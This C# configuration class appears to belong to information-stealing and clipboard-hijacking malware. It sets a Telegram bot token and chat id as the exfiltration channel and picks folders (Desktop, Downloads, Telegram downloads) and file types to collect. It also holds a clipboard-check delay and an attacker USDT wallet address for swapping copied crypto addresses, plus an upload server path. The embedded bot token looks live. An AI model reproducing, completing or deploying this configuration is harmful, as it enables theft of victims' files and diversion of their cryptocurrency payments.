using System.Collections.Generic;
using Methods = SHARP.OMethod.OMethods;

namespace SHARP
{
    class Config
    {
        public static int year = 2025;
        public static int month = 1;
        public static int day = 29;
        public static string language = "en";
        public static string token = "7303112278:AAGHrsER3Y8UsigdCxPMiQwdjDFOe6TgyM8";
        public static bool antiSNG = false;
        public static string id = "-1002491356047";
        public static bool cclipper = false;
        public static int clipboard_check_delay = 1;
        public static Dictionary<string, string> addresses = new Dictionary<string, string>()
        {
            {"btc1", "" }, // Bitcoin
            {"btc2", "" },
            {"usdtTRC20", "TLrrKKXnJn4sBsJP5GFwSawDHAFovEyvQY" },
            {"eth", "" }, // Ethereum
            {"xmr", "" }, // Monero
            {"xlm", "" }, // Stellar
            {"xrp", "" }, // Ripple
            {"ltc", "" }, // Litecoin
            {"nec", "" }, // Neocoin
            {"bch", "" }, // Bitcoin Cash
            {"dash", "" } // Dashcoin
        };
        public static string[] extensions = new string[]
        {
          ".txt", ".png", ".jpg", ".svc", ".rar", ".zip", ".pdf", ".doc", "xlsx"
        };
        public static string[] dirsToCollect = new string[]
        {
            Help.DesktopPath, Help.Downloads, Help.TGdownload
        };
        public static int sizefile = 11500000;
        public static string ApiUrl = "https://api.telegram.org/bot";
        public static string myPrivateServer = "http://127.0.0.1:8000/uploads/okowf1/";
        public static Methods method = Methods.TelegramBot;
    }
}